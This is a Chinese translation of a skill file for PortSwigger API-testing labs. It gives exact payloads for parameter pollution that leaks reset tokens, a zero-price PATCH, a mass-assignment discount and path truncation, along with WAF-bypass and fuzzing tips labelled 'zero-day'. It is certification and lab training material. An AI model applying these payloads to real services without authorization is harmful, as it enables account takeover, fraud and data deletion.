---
name: API Testing — Deep Dive
title: API 测试 — 深度解析
description: 完整的 PortSwigger 深度解析，包含每个实验变体的精确 Payload，以及零日技术
platforms: [all]
severity_hint: 按实际影响评估（原难度：advanced）
tags: [portswigger, deep-dive, exploitation, zero-day, lab-solutions]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/deep-dive-labs/api-testing-labs/SKILL.md
license: Apache-2.0（仓库 LICENSE）
author: 未署名（上游仓库）
---

# API 测试 — 深度解析

> **深度解析实验手册** — 每个 PortSwigger 实验变体，附带精确 Payload、
> 绕过技术与零日扩展。🟢 学徒 🟡 从业者 🔴 专家

## 使用场景
- BSCP 认证备考
- 真实世界的漏洞赏金狩猎
- 构建漏洞利用链
- 理解绕过技术

## 前置条件
- Burp Suite Professional
- Burp Collaborator / interactsh
- 已配置代理的浏览器


## 工作流程
### 阶段 1：侦察
- 识别输入向量、参数与应用程序行为。
### 阶段 2：利用
- 应用标准的实验 Payload。
### 阶段 3：零日升级
- 对过滤器进行模糊测试、绕过 WAF，并与其他漏洞组合。

## 实验手册

### 实验 1：利用文档 🟢 学徒
找到 `/api` 文档端点 → 发现 `/api/user/carlos` DELETE 端点 → 删除用户。
---

### 实验 2：服务端参数污染查询 🟡 从业者
```http
POST /forgot-password HTTP/1.1

username=administrator%26field=reset_token
```
`%26` = `&` → 向服务端 API 调用注入额外参数 → 泄露重置令牌。
---

### 实验 3：未使用的 API 端点 🟡 从业者
将 `GET /api/products/1/price` 改为 `PATCH` 方法：
```json
{"price":0}
```
→ 以 $0 购买产品。
---

### 实验 4：批量赋值 🟡 从业者
```json
{"chosen_discount":{"percentage":100}}
```
在结账请求中加入 discount 对象 → 应用 100% 折扣。
---

### 实验 5：参数污染 REST URL 🟡 从业者
```
username=administrator#
```
服务器构造：`/api/users/administrator#/field` → `#` 截断路径 → 返回包含 token 的完整用户对象。
---


## 蓝队检测
- 监控访问日志中的异常 Payload。
- 在适用处实施严格的输入验证与参数化查询。
- 创建掩盖通用攻击模式的 WAF 规则。

## 零日研究
当标准技术失败时：
1. 识别过滤器/WAF
2. 使用 Burp Intruder 自定义字典进行模糊测试
3. 在 GitHub/Twitter 上搜索新的绕过方法
4. 与其他漏洞组合以升级影响
5. 尝试编码变体：URL、双重 URL、unicode、十六进制


## 关键概念
| 概念 | 描述 |
|---------|-------------|
| PortSwigger 向量 | 针对漏洞类别的标准化方法。 |
| Payload 编码 | 修改 Payload 以绕过基础字符串匹配的 WAF。 |


## 输出格式
```
漏洞深度解析报告
==============================
目标向量：[端点]
绕过技术：[绕过说明]
使用的 Payload：[Payload]
影响说明：[影响]
```

## 🔵 蓝队
- 部署健壮的 WAF 规则以检测异常。
- 监控日志中的异常访问模式。

## 🛡️ 修复与缓解策略
- **输入验证：** 对所有输入进行清洗与严格的类型检查。
- **最小权限：** 约束组件的执行边界。


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- [PortSwigger Labs](https://portswigger.net/web-security/all-labs)
- [PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings)
- [HackTricks](https://book.hacktricks.xyz/)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/deep-dive-labs/api-testing-labs/SKILL.md)
> 作者：未署名（上游仓库）；许可证：Apache-2.0（仓库 LICENSE）
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
